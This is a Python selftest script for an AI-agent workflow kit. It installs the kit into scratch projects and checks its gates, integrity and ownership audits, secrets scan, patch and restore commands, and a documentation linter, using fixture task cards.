#!/usr/bin/env python3
"""selftest.py [--jobs N] [workdir] | selftest.py --lint-only - proves the kit end to end: installs it into throw-away projects
and exercises every guard (green path AND red path), then runs the doc-rot guard (kit-lint) on the kit tree.
Needs only python3. Prints one line per check; exit 0 only if every check passes (SKIP is not a failure).
The scratch dir it made itself (awkit_selftest_*) is removed on PASS and kept on FAIL; a workdir you pass is never removed.
  --lint-only   run only the kit-lint section (fast, no install)
  --jobs N      at most N parts at once, each in its own process with its own work and temp folder (1 = one at a time).
                The output of a part is printed in one piece, in the order of PARTS; `PART-FAIL <part>` = it gave no result.
Env: AW_BASH=<path to bash> forces the shell used by the wrapper checks (a bare `bash` from Python on Windows is WSL)."""
import importlib.util
import io
import json
import os
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.dont_write_bytecode = True   # kit-lint imports aw.py: a .pyc left in payload/ would be installed into every project
KIT = Path(__file__).resolve().parent
PRISTINE_NAMES = [
    "init installs", "re-init never overwrites (collisions go to kit_stage)", "gate OK on green suite, count=3",
    "gate.sh wrapper works", "raw tail evidence written", "raise without --i-am-architect refused", "raise to 3",
    "floor cannot be lowered", "RED: failing test -> GATE FAIL", "ratchet: fewer tests than floor -> GATE FAIL",
    "restored -> GATE OK", "no baseline -> UNMEASURED (not a silent pass)", "baseline write refused for non-architect",
    "baseline written", "integrity OK on baseline", "RED: frozen file changed -> FAIL", "--allow tolerates declared drift",
    "RED: metric above ceiling -> FAIL", "RED: ZERO metric non-zero -> FAIL", "ceiling only falls (2 -> 1)",
    "RED: key-like text -> SECRETS FAIL, file:line only", "RED: .env not git-ignored -> FAIL (name only)",
    "ignored .env -> WARN, audit passes", "RED: file outside OWNS -> FAIL", "OWNS respected -> audit PASS + ledger block",
    "architect append is allowed", "RED: rewritten ledger history -> FAIL", "assert-once patch applies once, keeps CRLF",
    "RED: patch whose OLD is gone -> refused, nothing written", "backup copies", "RED: backup refuses to overwrite",
    "worker asks via QUESTIONS.md (Q-001)", "report <= 60 lines, lists open question", "ANSWER closes the question",
]
fails, skips, checks = [], [], []
LOG = []


def check(name, cond, info=""):
    checks.append(name)
    if not cond and os.environ.get("AW_DEBUG"):
        print(f"DEBUG {name!r} got: {str(info)!r}")
    print(("PASS " if cond else "FAIL ") + name + ("" if cond else f"  <- {str(info)[:300]}"))
    if not cond:
        fails.append(name)


def skip(name, why):
    skips.append(name)
    print(f"SKIP {name} (UNMEASURED: {why})")


def sh(args, cwd=None, env=None, timeout=300):
    e = dict(os.environ)
    e.update(env or {})
    r = subprocess.run([str(a) for a in args], cwd=str(cwd or os.getcwd()), stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                       encoding="utf-8", errors="replace", timeout=timeout, env=e)
    return r.returncode, r.stdout or ""


def find_bash():
    """A real bash: env AW_BASH, then shutil.which rejecting System32/WSL, then the usual git-bash paths."""
    cands = []
    if os.environ.get("AW_BASH"):
        cands.append(os.environ["AW_BASH"])
    w = shutil.which("bash")
    if w:
        cands.append(w)
    if os.name == "nt":
        for base in (os.environ.get("ProgramFiles", "C:/Program Files"), os.environ.get("ProgramFiles(x86)", "C:/Program Files (x86)"),
                     os.environ.get("LOCALAPPDATA", "")):
            if base:
                cands += [base + "/Git/bin/bash.exe", base + "/Git/usr/bin/bash.exe", base + "/Programs/Git/bin/bash.exe"]
    else:
        cands += ["/bin/bash", "/usr/bin/bash"]
    for c in cands:
        try:
            p = Path(c)
            if not p.is_file():
                continue
        except OSError:
            continue
        low = str(p).lower().replace("\\", "/")
        if "/windows/system32/" in low or "windowsapps" in low:
            continue
        return str(p)
    return None


BASH = find_bash()


def new_project(root: Path, name: str, tests: int = 3):
    """Install a throw-away project with a tiny unittest suite wired into kit.env."""
    P = root / name
    rc, out = sh([sys.executable, str(KIT / "init_project.py"), str(P), "--name", name])
    assert rc == 0, out
    (P / "tests").mkdir(exist_ok=True)
    (P / "tests/__init__.py").write_text("", encoding="utf-8", newline="")
    (P / "tests/test_a.py").write_text(
        "import unittest\nclass T(unittest.TestCase):\n" + "".join(f"    def test_{i}(self): pass\n" for i in range(1, tests + 1)),
        encoding="utf-8")
    env = (P / "tools/kit.env").read_text(encoding="utf-8")
    env = env.replace("TEST_CMD=python3 -m pytest -q", f"TEST_CMD={sys.executable} -I -B -m unittest discover -s tests -t . -v")
    env = env.replace("COUNT_REGEX=(\\d+) passed", "COUNT_REGEX=Ran (\\d+) tests?")
    env = env.replace("PY=python3", f"PY={sys.executable}")
    (P / "tools/kit.env").write_text(env, encoding="utf-8", newline="")
    (P / ".gitignore").write_text("backups/\nkit_stage/\n", encoding="utf-8", newline="")
    return P


def aw(P: Path, *a, env=None, timeout=300):
    return sh([sys.executable, "-I", "-B", "tools/aw.py", *a], cwd=P, env=env, timeout=timeout)


# ================================================================ kit-lint (data-driven doc-rot guard)
GENERATED = (  # paths a project creates at run time; every other referenced path must exist in payload/
    ".aw/baseline.json", ".aw/baseline.log", ".aw/ledger.json", ".aw/task-start", ".aw/test_shape.json",
    ".hermes/plans/REPORT_latest.md", ".hermes/plans/LEARN_latest.md", ".hermes/plans/gate_output/*", ".hermes/plans/backups/*",
    ".hermes/plans/HANDOFF_*.md", ".hermes/plans/QUESTIONNAIRE_*.md", ".hermes/plans/AUTHOR_ANSWERS_*.md",
    ".hermes/plans/ROADMAP_*.md", ".hermes/plans/cards/QUEUE_*.md", ".hermes/plans/cards/T-*.md",
    ".hermes/plans/cards/CHK-*.md", ".hermes/plans/cards/SPEC-*.md", ".hermes/plans/GUIDE.md",
    "kit_stage/*", "_to_delete/*",
)
LINT_SKIP = ("selftest.py", "IDEA.md", "CHANGELOG.md")   # fixtures/history: their sample text is data, not docs
BUDGETS = [
    ("payload/.hermes/prompts/WORKER.md", 6500), ("payload/.hermes/prompts/ARCHITECT.md", 9000), ("payload/.hermes/prompts/SWARM.md", 10000),
    ("payload/.hermes/plans/CARD_PATTERNS.md", 13500), ("payload/.hermes/plans/PLAYBOOK.md", 11000),
    ("payload/.hermes/plans/START_BLOCKS.md", 6500), ("payload/.hermes/plans/TASK_CARD.template.md", 4500),
    ("docs/GUIDE.bg.md", 20000), ("docs/GUIDE.en.md", 20000), ("docs/START_HERE.md", 4500),
]
PLAN_BUDGET = 4500
MARKERS = [
    ("payload/.hermes/prompts/WORKER.md", [r"PASS T-NNN gate=OK count=", r"STOP: <key> missing in <path>", r"QUEUE DONE",
                                         r"characterization\): skip", r"UNMEASURED, witness", r"gate_output/ files it names"]),
    ("payload/.hermes/prompts/ARCHITECT.md", [r"`AGENTS\.md` whole", r"not a kit project"]),
    ("payload/.hermes/plans/cards/QUEUE.template.md", [r"Chain:", r"QUEUE DONE <n PASS> / <n FAIL> / <n STOP>"]),
    ("payload/.hermes/plans/WORKLOG.md", [r"## T-NNN \| <date -Iseconds> \| PASS\|FAIL"]),
    ("payload/.hermes/plans/QUESTIONS.md", [r"ANSWER Q-NNN"]),
    ("payload/.hermes/plans/AUDIT_LEDGER.md", [r"^## 8\. RE-AUDIT LOG"]),
    ("payload/.hermes/plans/MODULES.md", [r"^\| ID \| Module \| Purpose \| OWNS \| Depends \| Wave \| Gate \| Decides \| Status \|"]),
]
FORBIDDEN_CMDS = {"integrity", "ratchet", "gate", "audit", "doctor", "start", "restore", "backup", "patch", "report", "ask", "answer",
                  "next-id", "card-lint", "dry-run", "queue-check", "modules", "improve", "after-timeout"}
RE_WR = re.compile(r"worker_report\.py\s+(--[a-z-]+)")
ENGINE_BUDGET = 1270   # CONTRACT asks ~900; v2.0.1 (17 commands incl. the card linter, a subset of the 46 rules) measured 1226 lines


def kit_files(kit: Path):
    out = []
    for p in sorted(kit.rglob("*")):
        if p.is_file() and not any(x in p.parts for x in ("__pycache__", ".mypy_cache", ".pytest_cache", ".ruff_cache", ".git", "kit_stage")):
            out.append((p, p.relative_to(kit).as_posix()))
    return out


def code_regions(text: str):
    """(kind, line_no, text) for fenced blocks and inline spans - prose is never scanned for commands."""
    out, fence, i = [], None, 0
    for n, ln in enumerate(text.split("\n"), 1):
        m = re.match(r"^\s{0,3}(```+|~~~+)", ln)
        if m:
            if fence is None:
                fence = m.group(1)[0]
                continue
            if m.group(1)[0] == fence:
                fence = None
                continue
        if fence is None:
            for s in re.findall(r"`([^`\n]+)`", ln):
                out.append(("span", n, s))
        else:
            out.append(("fence", n, ln))
    return out


def kit_lint(kit: Path = KIT, engine: Path | None = None) -> list:
    """Doc-rot guard: every command/path/placeholder/budget/marker in the kit's text must be real. Findings = [(where, msg)]."""
    f: list = []
    engine = engine or kit / "payload/tools/aw.py"
    spec = importlib.util.spec_from_file_location("awkit_engine_for_lint", engine)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    cmds = {k: v[2] for k, v in mod.COMMANDS.items()}
    doc = mod.__doc__ or ""
    for c in cmds:
        if not re.search(rf"^\s+{re.escape(c)}\b", doc, re.M):
            f.append(("payload/tools/aw.py", f"command {c!r} missing from the --help docstring"))
    files = kit_files(kit)
    payload = kit / "payload"
    pl = {rel for _p, rel in kit_files(payload)}
    kitrel = {rel for _p, rel in files}   # kit-level docs (docs/, profiles/) are real paths too
    gen = list(GENERATED)
    texts = [(p, rel) for p, rel in files if p.suffix in (".md", ".py", ".env", ".txt", "")
             and rel != "payload/tools/aw.py" and rel not in LINT_SKIP and not rel.startswith("dev/")]
    for p, rel in texts:
        try:
            text = p.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        for kind, n, chunk in code_regions(text):
            for m in re.finditer(r"aw\.py[\"'\s]+([a-z][a-z-]*)", chunk):
                if m.group(1) not in FORBIDDEN_CMDS:
                    f.append((f"{rel}:{n}", f"`aw.py {m.group(1)}` is not a command -> real: {', '.join(sorted(FORBIDDEN_CMDS))}"))
                    continue
                rest = chunk[m.end():].split(chr(10), 1)[0].split(chr(96), 1)[0]   # flags: same line, same inline span
                # flags come from the engine itself: this command's booleans + the shared valued flags
                for flag in re.findall(r"\s(--[a-z][a-z-]+)", rest):
                    if flag not in set(cmds[m.group(1)]) | set(mod.VAL_FLAGS) | {"--help"}:
                        f.append((f"{rel}:{n}", f"`aw.py {m.group(1)} {flag}`: {flag} is not a flag of {m.group(1)} -> "
                                               + (f"its flags: {', '.join(cmds[m.group(1)]) or 'none'}")))
            for m in RE_WR.finditer(chunk):
                if m.group(1) not in ("--ask",):
                    f.append((f"{rel}:{n}", f"worker_report.py {m.group(1)} is not a real flag (only --ask)"))
            for tok in (re.findall(r"`([^`\n]+)`", chunk) if kind == "fence" else [chunk.strip().strip("`")]):
                tok = tok.strip().rstrip(".,;:")
                tok = tok.split()[0] if " " in tok else tok          # a span may be "tools/aw.py audit": take the path
                if not re.match(r"^`?([.]?(hermes|aw|tools)/|AGENTS\.md|docs/|profiles/|dev/)", tok):
                    continue
                norm = re.sub(r"<[^>]*>", "*", tok).replace("\\", "/").rstrip("/")
                ok = False
                for n1 in _brace(norm):
                    if (any(fnmatch_ok(n1, g) for g in gen) or any(fnmatch_ok(x, n1) for x in pl)
                            or any(fnmatch_ok(x, n1 + "/*") for x in pl) or any(fnmatch_ok(x, n1) for x in kitrel)
                            or any(fnmatch_ok(x, n1 + "/*") for x in kitrel)):
                        ok = True
                        break
                if not ok:
                    f.append((f"{rel}:{n}", f"`{tok}` does not exist in payload/ nor on the GENERATED list -> create it or fix the path"))
    allowed = {"PROJECT_NAME", "DATE", "OWNER", "REPLY_LANG"}
    for p, rel in files:
        if not (rel.startswith("payload/") or rel.startswith("docs/") or rel.startswith("profiles/")):
            continue
        raw = p.read_bytes()
        if b"\r" in raw:
            f.append((rel, "CRLF/CR in a payload file -> save LF (.gitattributes only declares the policy)"))
        if raw.startswith(b"\xef\xbb\xbf"):
            f.append((rel, "UTF-8 BOM -> strip it (a heredoc terminator then never matches)"))
        try:
            text = raw.decode("utf-8")
        except UnicodeDecodeError:
            f.append((rel, "not valid UTF-8"))
            continue
        for ph in re.findall(r"\{\{\s*([A-Za-z_][A-Za-z0-9_]*)\s*\}\}", text):
            if ph not in allowed:
                f.append((rel, f"placeholder {{{{{ph}}}}} is not one of the 4 allowed ({', '.join(sorted(allowed))}) -> init_project cannot fill it"))
    for want, limit in BUDGETS:
        t = (kit / want).read_text(encoding="utf-8", errors="replace") if (kit / want).is_file() else ""
        if len(t) > limit:
            f.append((want, f"{len(t)} chars > budget {limit} -> cut, a prompt is paid on every turn"))
    for p, rel in files:
        if rel.startswith("payload/.hermes/plans/") and rel.endswith(".md") and "template" not in rel.lower() and rel not in ("payload/.hermes/plans/PLAYBOOK.md", "payload/.hermes/plans/CARD_PATTERNS.md", "payload/.hermes/plans/START_BLOCKS.md", "payload/.hermes/plans/MODULES.md", "payload/.hermes/plans/ROADMAP.md", "payload/.hermes/plans/GUIDE.md"):
            n = len(p.read_text(encoding="utf-8", errors="replace"))
            if n > PLAN_BUDGET:
                f.append((rel, f"{n} chars > plan-template budget {PLAN_BUDGET}"))
    for rel, pats in MARKERS:
        p = kit / rel
        t = p.read_text(encoding="utf-8", errors="replace") if p.is_file() else ""
        for pat in pats:
            if not re.search(pat, t, re.M):
                f.append((rel, f"missing machine marker /{pat}/ -> engine, docs and selftest grep this literal"))
    # the owner docs name paste blocks (BLOCK 0, BLOCK Q ...): each must be defined in START_BLOCKS.md
    sbp = kit / "payload/.hermes/plans/START_BLOCKS.md"
    defined = set(re.findall(r"(?m)^## BLOCK (\w+)\b", sbp.read_text(encoding="utf-8", errors="replace") if sbp.is_file() else ""))
    for p, rel in files:
        if rel.startswith("docs/") and rel.endswith(".md"):
            for b in sorted(set(re.findall(r"\bBLOCK ([0-9A-Z])\b", p.read_text(encoding="utf-8", errors="replace")))):
                if b not in defined:
                    f.append((rel, f"BLOCK {b} is not defined in START_BLOCKS.md (defined: {', '.join(sorted(defined))})"))
    eng = (kit / "payload/tools/aw.py").read_text(encoding="utf-8", errors="replace")
    if len(eng.splitlines()) > ENGINE_BUDGET:
        f.append(("payload/tools/aw.py", f"{len(eng.splitlines())} lines > ENGINE_BUDGET={ENGINE_BUDGET}"
                  " -> split card-lint data out or cut a command (architect decision)"))
    # the owner guides quote tool output literally: every run of 3+ lowercase words inside a quoted span must be printable by a tool
    corpus = re.sub(r"\s+", " ", " ".join(p.read_text(encoding="utf-8", errors="replace") for p, rel in files
                                         if rel.startswith("payload/tools/") or rel in ("init_project.py", "selftest.py")))
    for p, rel in files:
        if not re.fullmatch(r"docs/(GUIDE\.(bg|en)|START_HERE)\.md", rel):
            continue
        for kind, n, chunk in code_regions(p.read_text(encoding="utf-8", errors="replace")):
            s = re.sub(r"<[^>]*>", "|", chunk)
            if kind not in ("span", "fence") or chunk.count("|") >= 2 or "+--" in chunk or re.search(r"[\u0400-\u04FF]|tools/|aw\.py|\.(md|py|json|txt|env)\b|^(python3|bash|git|cd|OWNS=)\b", s):
                continue
            for run in re.findall(r"(?:[a-z][a-z_]*[,:.?)]*\s+){2,}[a-z][a-z_]*[,:.?)]*", s):
                run = re.sub(r"\s+", " ", run).strip(" ,:.?)")
                if run not in corpus:
                    f.append((f"{rel}:{n}", f"quoted tool output {run!r} is not printed by any tool -> quote the real line"))
    return f


def fnmatch_ok(rel: str, pat: str) -> bool:
    import fnmatch
    return fnmatch.fnmatch(rel, pat) or rel == pat


def _brace(s: str) -> list:
    """Expand one level of shell-style {a,b} alternatives: docs write `.hermes/plans/{A,B}.md`."""
    m = re.search(r"\{([^{}]*)\}", s)
    if not m:
        return [s]
    out = []
    for part in m.group(1).split(","):
        out.extend(_brace(s[:m.start()] + part.strip() + s[m.end():]))
    return out


def section_lint(work: Path):
    print("\n-- kit-lint (doc-rot guard: commands, paths, placeholders, LF, budgets, markers)")
    f = kit_lint()
    print(f"   lint findings on {KIT.name}: {len(f)}")
    for w, m in f[:40]:
        print(f"   LINT {w}: {m}")
    check("kit-lint clean on the kit tree", not f, f[:6])
    laws = ("payload/.hermes/prompts/WORKER.md", "payload/.hermes/plans/PLAYBOOK.md", "profiles/hermes-worker.SOUL.md", "profiles/hermes-architect.SOUL.md")
    nolaw = [rel for rel in laws if not re.search(r"LAW-3[^\n]*every command[^\n]*except a LAW-4 heredoc write[^\n]*no `timeout`, no `bash`", (KIT / rel).read_text(encoding="utf-8"))]
    check("LAW-3 says `except a LAW-4 heredoc write ... no `timeout`, no `bash`` in WORKER.md, PLAYBOOK.md and both SOUL templates (2.7.1: `timeout` led every command, so the Hermes terminal scanned a heredoc body for ' & '; a pilot worker then wrapped the write in `timeout bash <<`)", not nolaw, nolaw)
    pr = subprocess.run([sys.executable, "-B", str(KIT / "dev/card_lint_reference/lint_probe.py"), "selftest"], capture_output=True, text=True, encoding="utf-8", errors="replace")
    check("dev/card_lint_reference: the reference linter passes its own selftest on the published rules (docs/CARD_LINT_RULES.md names it)", pr.returncode == 0 and "SELFTEST PASS" in pr.stdout, (pr.stdout + pr.stderr)[-300:])
    dl = subprocess.run([sys.executable, "-B", str(KIT / "dev/card_lint_reference/diff_lint.py"), str(KIT)], capture_output=True, text=True, encoding="utf-8", errors="replace")
    check("dev/diff_lint: engine card-lint vs the reference = 3 fixtures clean + CHK-007 fires L54 (the known F-02 victim, S-128: its STEPS row 1 writes gate_output/CHK-007.txt and its GATE row 1 runs gate.sh CHK-007; S-158: T-043 and CHK-007 also fire L60 on their unguarded pipe rows, the reference does not implement L60), 15 of 39 variants missed; S-167: T-043, T-044 and CHK-007 also fire L61 (SPEC-002 as a WARN) because no fixture proof carries `ROWS sha=`, the reference does not implement L61", any("DIFF CHK-007" in ln and "fired=['L54', 'L60', 'L61']" in ln for ln in dl.stdout.splitlines()) and any("DIFF T-043" in ln and "fired=['L60', 'L61']" in ln for ln in dl.stdout.splitlines()) and any("DIFF T-044" in ln and "fired=['L61']" in ln for ln in dl.stdout.splitlines()) and "fixtures_diff=3 mutants=39 missed=15 " in dl.stdout, dl.stdout[-250:])
    qt = (KIT / "payload/.hermes/plans/cards/QUEUE.template.md").read_text(encoding="utf-8")
    chain_lines = [ln.strip()[:40] for ln in qt.splitlines() if ln.strip().startswith("Chain:")]
    check("QUEUE.template.md has exactly one Chain: line (queue-check counts indented ones: a worked example made every copy fail)", len(chain_lines) == 1, chain_lines)
    # red path: a deliberately broken copy must be caught by every area
    bad = work / "badkit"
    (bad / "payload/tools").mkdir(parents=True, exist_ok=True)
    (bad / "payload/.hermes/prompts").mkdir(parents=True, exist_ok=True)
    (bad / "payload/.hermes/plans/cards").mkdir(parents=True, exist_ok=True)
    (bad / "docs").mkdir(parents=True, exist_ok=True)
    shutil.copy(KIT / "payload/tools/aw.py", bad / "payload/tools/aw.py")
    for rel, pats in MARKERS:
        (bad / rel).parent.mkdir(parents=True, exist_ok=True)
        (bad / rel).write_text("marker-less\n", encoding="utf-8", newline="")
    (bad / "payload/.hermes/plans/PLAN_latest.md").write_text(
        "# plan\nrun `python3 tools/aw.py frobnicate` then `aw.py gate --nope`\nsee `.hermes/plans/does_not_exist.md`\n",
        encoding="utf-8", newline="")
    (bad / "payload/.hermes/prompts/WORKER.md").write_text("{{PROJECT_NAME}} {{NOPE}}\n", encoding="utf-8", newline="")
    (bad / "payload/.hermes/plans/cards/QUEUE.template.md").write_bytes(b"Chain: base=0\r\n")
    (bad / "docs/GUIDE.en.md").write_text("x" * (dict(BUDGETS)["docs/GUIDE.en.md"] + 1), encoding="utf-8", newline="")
    (bad / "docs/GUIDE.bg.md").write_text("see `WARN the frobnicator is wedged badly` now\n", encoding="utf-8", newline="")
    (bad / "payload/tools/worker_report.py").write_text("`worker_report.py --repot`\n", encoding="utf-8", newline="")
    (bad / "docs/START_HERE.md").write_text("paste BLOCK Z now\n", encoding="utf-8", newline="")
    bf = kit_lint(bad, bad / "payload/tools/aw.py")
    areas = {"unknown-command": any("is not a command" in m for _w, m in bf), "unknown-flag": any("is not a flag" in m for _w, m in bf),
             "missing-path": any("does not exist" in m for _w, m in bf), "placeholder": any("placeholder" in m and "allowed" in m for _w, m in bf),
             "crlf": any("CRLF" in m for _w, m in bf), "budget": any("budget" in m for _w, m in bf),
             "marker": any("machine marker" in m for _w, m in bf),
             "invented-output": any("quoted tool output" in m for _w, m in bf),
             "block-ref": any("is not defined in START_BLOCKS" in m for _w, m in bf)}
    for k, v in areas.items():
        check(f"kit-lint RED catches {k}", v, [m for _w, m in bf][:8])
    shutil.rmtree(bad, ignore_errors=True)


def pin61(text):
    """S-167: fixture helper, puts the `ROWS sha=` line of the card's current command rows under its DRY-RUN PROOF heading (card-lint L61)."""
    if not isinstance(text, str) or "ROWS sha=" in text: return text
    import importlib.util
    sp = importlib.util.spec_from_file_location("cardlint_pin61", KIT / "payload/tools/cardlint.py"); m = importlib.util.module_from_spec(sp); sp.loader.exec_module(m)
    return text.replace("## DRY-RUN PROOF\n", "## DRY-RUN PROOF\nDRY-RUN T-050 ROWS sha=" + m.dry_sha(m.parse_card(text)) + " n=0\n", 1)
LINT_CARD_ROTE = """# T-050 - probe
Status: READY | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none

## GOAL
After this card `src/a.py` exists, proven by `GATE OK count=3 min=3`.

## OWNS
- src/a.py

## READ-ONLY
- everything else

## PRE-FLIGHT
| # | Command | Expected |
|---|---|---|
| 1 | `timeout --signal=KILL 590 bash tools/gate.sh pre-T-050` | `GATE OK count=3 min=3` |
| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity` | `INTEGRITY OK frozen=0 metrics=0` |

## BACKUP
`timeout --signal=KILL 120 python3 -I -B tools/aw.py start T-050`
NEW: src/a.py

## STEPS
| # | Action | Expected |
|---|---|---|
| 1 | write `src/a.py` (block below) | `file exists` |
| 2 | `timeout --signal=KILL 30 bash -o pipefail -c 'python3 -c "print(1)" | tail -1'` | `1` |

```bash
cat > src/a.py <<'EOF'
x = 1
EOF
```

## RED PROOF
n/a - characterization: the check must pass on the first run

## GATE
CHAIN: ran=3 +0 -> ran=3 (MEASURED)
| # | Command | Expected |
|---|---|---|
| 1 | `timeout --signal=KILL 590 bash tools/gate.sh T-050` | `GATE OK count=3 min=3` |
| 2 | `timeout --signal=KILL 300 env OWNS='src/a.py' bash tools/re_audit.sh T-050` | `AUDIT PASS` |

## INVARIANTS
- no frozen file, no new dependency, no commit

## STOP
Mismatch => ROLLBACK, FAIL format, `--ask`.

## ROLLBACK
`python3 -I -B tools/aw.py restore T-050` => `RESTORED 0 file(s) from backups/T-050/`.

## EVIDENCE
gate_output/T-050.txt + WORKLOG entry.

## AFTER
Architect: re-baseline? no.

## DRY-RUN PROOF
```bash
$ bash tools/gate.sh pre-T-050
GATE OK count=3 min=3
$ python3 -I -B tools/aw.py integrity
INTEGRITY OK frozen=0 metrics=0 (core=32)
```
"""
LINT_CARD_SPEC = """# SPEC-050 - probe
Status: READY | Lane: SPEC | Depends: - | Module: - | Author decisions needed: none
Executor: claude-sonnet (strong model, separate session)

## GOAL
After this card the page matches the reference screenshot, proven by the executor's own tests.

## OWNS
- web/index.html

## READ-ONLY
- everything else

## PRE-FLIGHT
| # | Command | Expected |
|---|---|---|
| 1 | `timeout --signal=KILL 590 bash tools/gate.sh pre-SPEC-050` | `GATE OK count=3 min=3` |
| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity` | `INTEGRITY OK frozen=0 metrics=0` |

## BACKUP
`timeout --signal=KILL 120 python3 -I -B tools/aw.py start SPEC-050`
NEW: none

## STEPS
Reference beside current state; the executor writes its tests FIRST; judgement on layout is the executor's.

## RED PROOF
The executor's new test fails before the page change.

## GATE
CHAIN: ran=3 +0 -> ran=3 (UNMEASURED)

## INVARIANTS
- no new route

## STOP
Mismatch => ROLLBACK, FAIL format, `--ask`.

## ROLLBACK
`python3 -I -B tools/aw.py restore SPEC-050` => `RESTORED 1 file(s) from backups/SPEC-050/`.

## EVIDENCE
gate_output/SPEC-050.txt + WORKLOG entry.

## AFTER
Architect: re-baseline? no.
"""


def section_gaps(work: Path):
    """Behaviour that a one-token change of aw.py could alter with the suite still green.
    Found by mutating the engine (2.8.1: 81 of 200 sampled mutants survived); each check below fails on at least one of them."""
    print("\n-- gaps found by mutating the engine")
    G = new_project(work, "gaps")
    plans = G / ".hermes/plans"

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    # ---- dispatch
    rc0, o0 = aw(G)
    rc1, o1 = aw(G, "--help")
    rc2, o2 = aw(G, "gat")
    rc3, o3 = aw(G, "gate", "--nope")
    check("dispatch: no command -> the command list and exit 2; --help -> exit 0; a typo names the nearest command; an unknown flag -> exit 2",
          rc0 == 2 and "card-lint" in o0 and rc1 == 0 and "card-lint" in o1 and rc2 == 2 and "did you mean `gate`?" in o2
          and rc3 == 2 and "unknown flag --nope" in o3 and "Traceback" not in o0 + o1 + o2 + o3, (rc0, rc1, rc2, o2, rc3, o3))

    # ---- gate: a count that was never parsed is a FAIL at any floor
    env0 = (G / "tools/kit.env").read_text(encoding="utf-8")
    put(G, "tools/kit.env", env0.replace("COUNT_REGEX=Ran (\\d+) tests?", "COUNT_REGEX=Nope (\\d+)"))
    rc, out = aw(G, "gate", "nocount")
    check("RED: a green suite whose output never matches COUNT_REGEX -> GATE FAIL count=0 min=0 reason=no-count-parsed (floor 0 forgives nothing)",
          rc == 1 and "GATE FAIL count=0 min=0 reason=no-count-parsed" in out, out)
    put(G, "tools/kit.env", env0.replace("TEST_DIR=.", "TEST_DIR=no_such_dir"))
    rc, out = aw(G, "gate", "nodir")
    check("RED: TEST_DIR that is not a directory -> exit 2 naming kit.env, no gate file", rc == 2 and "is not a directory" in out
          and not (plans / "gate_output/nodir.txt").exists(), out)
    put(G, "tools/kit.env", env0)

    # ---- ask / answer
    (plans / "QUESTIONS.md").unlink()
    rc1, o1 = aw(G, "ask", "first?")
    rc2, o2 = aw(G, "ask", "second?")
    rc3, o3 = aw(G, "ask")
    q = (plans / "QUESTIONS.md").read_text(encoding="utf-8")
    check("ask: creates a missing QUESTIONS.md; the second question is Q-002 and the first one stays; no text -> usage, exit 2",
          rc1 == 0 and "ASKED Q-001" in o1 and "ASKED Q-002" in o2 and "## Q-001 |" in q and "> first?" in q and "> second?" in q
          and rc3 == 2 and "usage" in o3, (o1, o2, rc3, o3, q))
    aw(G, "answer", "Q-001", "180000", "ms")
    put(G, ".hermes/plans/QUESTIONS.md", (plans / "QUESTIONS.md").read_text(encoding="utf-8").rstrip("\n"))
    aw(G, "answer", "Q-002", "yes")
    rcb, ob = aw(G, "answer", "QQ-1", "x")
    q = (plans / "QUESTIONS.md").read_text(encoding="utf-8")
    check("answer: every word reaches the ANSWER line; one line break before it with or without a trailing newline in the file; a bad id -> exit 2",
          bool(re.search(r"(?m)^ANSWER Q-001 \d{4}-\d\d-\d\d 180000 ms$", q)) and bool(re.search(r"(?m)^ANSWER Q-002 \d{4}-\d\d-\d\d yes$", q))
          and "\n\nANSWER" not in q and rcb == 2 and "'QQ-1' is not a question id" in ob, (q[-300:], rcb, ob))

    # ---- report: the newest gate file, not a neighbour
    aw(G, "gate", "older")
    aw(G, "gate", "newer")
    t = time.time()
    for f in (plans / "gate_output").glob("*.txt"):
        os.utime(f, (t - 900, t - 900) if f.name != "newer.txt" else (t, t))
    aw(G, "report")
    rep = (plans / "REPORT_latest.md").read_text(encoding="utf-8")
    check("report: `last gate file` is the newest file in gate_output/", "last gate file: newer.txt @ " in rep, rep[:400])

    # ---- restore: a file the card created is reported, never deleted
    put(G, "src/x.py", "v1\n")
    aw(G, "start", "T-060")
    aw(G, "backup", "T-060", "src/x.py")
    put(G, "src/x.py", "v2\n")
    put(G, "src/new.py", "created by the card\n")
    rc, out = aw(G, "restore", "T-060")
    check("restore: puts the backup back, prints NOT-RESTORED-NEW for a file the card created and leaves that file in place",
          rc == 0 and "NOT-RESTORED-NEW src/new.py" in out and "RESTORED 1 file(s) from backups/T-060/" in out
          and (G / "src/x.py").read_bytes() == b"v1\n" and (G / "src/new.py").is_file(), out)

    # ---- patch: a block that grows keeps every line break, at EOF and with mixed endings
    put(G, "old_g.txt", "a = 1\n")
    put(G, "new_g.txt", "a = 1\nb = 2\n")
    put(G, "src/eof.txt", b"x = 0\na = 1")
    put(G, "src/eofcr.txt", b"x = 0\r\na = 1")
    rc1, o1 = aw(G, "patch", "src/eof.txt", "old_g.txt", "new_g.txt")
    rc2, o2 = aw(G, "patch", "src/eofcr.txt", "old_g.txt", "new_g.txt")
    check("patch: the last line of a file without a final newline grows into two lines, not into one glued line (2.8.1 wrote `a = 1b = 2`)",
          rc1 == 0 and (G / "src/eof.txt").read_bytes() == b"x = 0\na = 1\nb = 2"
          and rc2 == 0 and (G / "src/eofcr.txt").read_bytes() == b"x = 0\r\na = 1\r\nb = 2", ((G / "src/eof.txt").read_bytes(), (G / "src/eofcr.txt").read_bytes()))
    put(G, "src/mixg.py", b"a = 1\r\nb = 2\nc = 3\n")
    put(G, "old_m.txt", "a = 1\nb = 2\n")
    put(G, "new_m.txt", "a = 1\nb = 2\nb2 = 7\n")
    rc, out = aw(G, "patch", "src/mixg.py", "old_m.txt", "new_m.txt")
    check("patch: a grown block in a mixed-ending file gives the added line the ending of the block's last line",
          rc == 0 and (G / "src/mixg.py").read_bytes() == b"a = 1\r\nb = 2\nb2 = 7\nc = 3\n", (G / "src/mixg.py").read_bytes())

    # ---- doctor: the OK lines of a fresh install, and the two WARNs they turn into
    rc, out = aw(G, "doctor")
    put(G, ".gitignore", ".env\nbackups/\nkit_stage/\n")
    (G / "AGENTS.md").rename(G / "AGENTS.md.off")
    rc2, out2 = aw(G, "doctor")
